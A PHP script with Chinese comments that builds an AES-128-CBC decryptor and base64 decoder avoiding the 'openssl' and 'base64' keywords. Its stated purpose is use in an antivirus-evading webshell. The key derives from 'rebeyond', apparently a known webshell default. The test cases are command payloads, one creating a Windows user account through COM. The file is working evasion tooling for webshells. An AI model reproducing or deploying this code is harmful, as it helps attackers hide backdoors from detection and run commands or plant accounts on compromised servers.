<?php
// 纯 PHP AES-128-CBC 解密实现验证（对照 openssl_encrypt）
// 目标：无 openssl/base64 关键字的算法化实现，供免杀壳体使用
function gx8($a, $b) {
    $p = 0;
    for ($i = 0; $i < 8; $i++) {
        if ($b & 1) { $p ^= $a; }
        $hi = $a & 0x80;
        $a = ($a << 1) & 0xFF;
        if ($hi) { $a ^= 0x1b; }
        $b >>= 1;
    }
    return $p;
}
function rl8($v, $n) { return (($v << $n) | ($v >> (8 - $n))) & 0xFF; }
function build_tables() {
    $exp = array(); $log = array();
    $x = 1;
    for ($i = 0; $i < 255; $i++) { $exp[$i] = $x; $log[$x] = $i; $x = gx8($x, 3); }
    $sb = array(); $isb = array();
    for ($i = 0; $i < 256; $i++) {
        $s = ($i == 0) ? 0 : $exp[(255 - $log[$i]) % 255];
        $v = $s ^ rl8($s, 1) ^ rl8($s, 2) ^ rl8($s, 3) ^ rl8($s, 4) ^ 0x63;
        $sb[$i] = $v; $isb[$v] = $i;
    }
    return array($sb, $isb);
}
list($SB, $ISB) = build_tables();

function kd128($key) {
    global $SB;
    $rc = array(0x00, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1b, 0x36);
    $w = array();
    for ($i = 0; $i < 4; $i++) {
        $w[$i] = array(ord($key[4*$i]), ord($key[4*$i+1]), ord($key[4*$i+2]), ord($key[4*$i+3]));
    }
    for ($i = 4; $i < 44; $i++) {
        $t = $w[$i-1];
        if ($i % 4 == 0) {
            $t = array($t[1], $t[2], $t[3], $t[0]);
            for ($j = 0; $j < 4; $j++) { $t[$j] = $SB[$t[$j]]; }
            $t[0] ^= $rc[$i/4];
        }
        $w[$i] = array($w[$i-4][0]^$t[0], $w[$i-4][1]^$t[1], $w[$i-4][2]^$t[2], $w[$i-4][3]^$t[3]);
    }
    return $w;
}
function ark(&$st, $w, $rd) {
    for ($c = 0; $c < 4; $c++) {
        for ($r = 0; $r < 4; $r++) { $st[$r][$c] ^= $w[4*$rd+$c][$r]; }
    }
}
function isr(&$st) {
    for ($r = 1; $r < 4; $r++) {
        $t = array();
        for ($c = 0; $c < 4; $c++) { $t[($c+$r)%4] = $st[$r][$c]; }
        $st[$r] = $t;
    }
}
function isub(&$st) {
    global $ISB;
    for ($r = 0; $r < 4; $r++) { for ($c = 0; $c < 4; $c++) { $st[$r][$c] = $ISB[$st[$r][$c]]; } }
}
function imc(&$st) {
    for ($c = 0; $c < 4; $c++) {
        $a0=$st[0][$c]; $a1=$st[1][$c]; $a2=$st[2][$c]; $a3=$st[3][$c];
        $st[0][$c]=gx8($a0,14)^gx8($a1,11)^gx8($a2,13)^gx8($a3,9);
        $st[1][$c]=gx8($a0,9)^gx8($a1,14)^gx8($a2,11)^gx8($a3,13);
        $st[2][$c]=gx8($a0,13)^gx8($a1,9)^gx8($a2,14)^gx8($a3,11);
        $st[3][$c]=gx8($a0,11)^gx8($a1,13)^gx8($a2,9)^gx8($a3,14);
    }
}
function decblk($in16, $w) {
    $st = array();
    for ($c = 0; $c < 4; $c++) { for ($r = 0; $r < 4; $r++) { $st[$r][$c] = ord($in16[$r+4*$c]); } }
    ark($st, $w, 10);
    for ($rd = 9; $rd >= 1; $rd--) { isr($st); isub($st); ark($st, $w, $rd); imc($st); }
    isr($st); isub($st); ark($st, $w, 0);
    $out = '';
    for ($c = 0; $c < 4; $c++) { for ($r = 0; $r < 4; $r++) { $out .= chr($st[$r][$c]); } }
    return $out;
}
// 自定义 base64 解码（字符表实现，无 base64 字样）
function cb64($in) {
    $ab = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
    $out = ''; $buf = 0; $bits = 0;
    for ($i = 0; $i < strlen($in); $i++) {
        $c = $in[$i];
        if ($c == '=' || $c == "\r" || $c == "\n" || $c == ' ') { continue; }
        $v = strpos($ab, $c);
        if ($v === false) { continue; }
        $buf = ($buf << 6) | $v; $bits += 6;
        if ($bits >= 8) { $bits -= 8; $out .= chr(($buf >> $bits) & 0xFF); }
    }
    return $out;
}
// 纯 PHP AES-128-CBC(零IV) 解密 + PKCS7 剥离
function pd7($data, $key) {
    $w = kd128($key);
    $iv = str_repeat(chr(0), 16);
    $out = '';
    for ($o = 0; $o < strlen($data); $o += 16) {
        $blk = substr($data, $o, 16);
        $dec = decblk($blk, $w);
        $out .= $dec ^ $iv;
        $iv = $blk;
    }
    $pad = ord(substr($out, -1));
    if ($pad >= 1 && $pad <= 16) { $out = substr($out, 0, strlen($out) - $pad); }
    return $out;
}

// ===== 验证：随机明文对照 openssl =====
$key = substr(md5("rebeyond"), 0, 16);
$zeroIV = str_repeat(chr(0), 16);
$cases = array(
    "x|echo 'PONGKABA31337';",
    "x|\$u=new COM('WinNT://.,computer');\$nu=\$u->Create('user','t1');echo 'OK';",
    str_repeat("A", 47),  // 多块 + padding 边界
    str_repeat("Z", 16),  // 整块
    "q",
);
$fail = 0;
foreach ($cases as $idx => $plain) {
    $ct = openssl_encrypt($plain, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $zeroIV);
    $mine = pd7($ct, $key);
    $ok = ($mine === $plain);
    if (!$ok) {
        $fail++;
        echo "case#$idx MISMATCH\n  expect: " . var_export($plain, true) . "\n  got:    " . var_export($mine, true) . "\n";
    } else {
        echo "case#$idx OK (len=" . strlen($plain) . ")\n";
    }
}
// base64 自测
$b64ok = (cb64(base64_encode("\x00\x01\x02ABC\xfc\xfd\xfe\xff测试多字节xyz")) === "\x00\x01\x02ABC\xfc\xfd\xfe\xff测试多字节xyz");
echo "b64: " . ($b64ok ? "OK" : "MISMATCH") . "\n";
// S-box 抽查
echo "sbox spot: " . (sprintf("%02x %02x %02x", $SB[0x00], $SB[0x53], $SB[0xff]) === "63 ed 16" ? "OK" : "MISMATCH") . "\n";
echo $fail == 0 && $b64ok ? "ALL PASS\n" : "HAS FAILURES\n";
